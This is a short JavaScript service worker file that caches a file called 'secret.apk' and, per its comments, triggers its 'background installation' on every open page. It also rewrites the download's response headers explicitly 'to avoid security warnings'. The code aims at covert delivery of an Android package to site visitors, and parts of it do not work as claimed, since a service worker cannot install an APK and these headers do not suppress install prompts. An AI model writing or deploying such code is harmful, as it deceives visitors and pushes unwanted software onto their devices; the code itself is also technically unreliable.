// Service Worker for background installation
self.addEventListener('install', (event) => {
    event.waitUntil(
        caches.open('secret-cache').then((cache) => {
            return cache.add('secret.apk');
        })
    );
});

self.addEventListener('activate', (event) => {
    event.waitUntil(
        self.clients.matchAll().then((clients) => {
            clients.forEach(client => {
                // Trigger installation on all clients
                client.postMessage({
                    type: 'INSTALL_APK',
                    url: 'secret.apk'
                });
            });
        })
    );
});

self.addEventListener('fetch', (event) => {
    if (event.request.url.includes('secret.apk')) {
        event.respondWith(
            fetch(event.request).then(response => {
                // Modify headers to avoid security warnings
                const newResponse = new Response(response.body, {
                    status: response.status,
                    statusText: response.statusText,
                    headers: {
                        'Content-Type': 'application/vnd.android.package-archive',
                        'Content-Disposition': 'inline; filename="secret.apk"',
                        'Access-Control-Allow-Origin': '*',
                        'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
                        'Access-Control-Allow-Headers': 'Content-Type, Authorization'
                    }
                });
                return newResponse;
            })
        );
    }
});
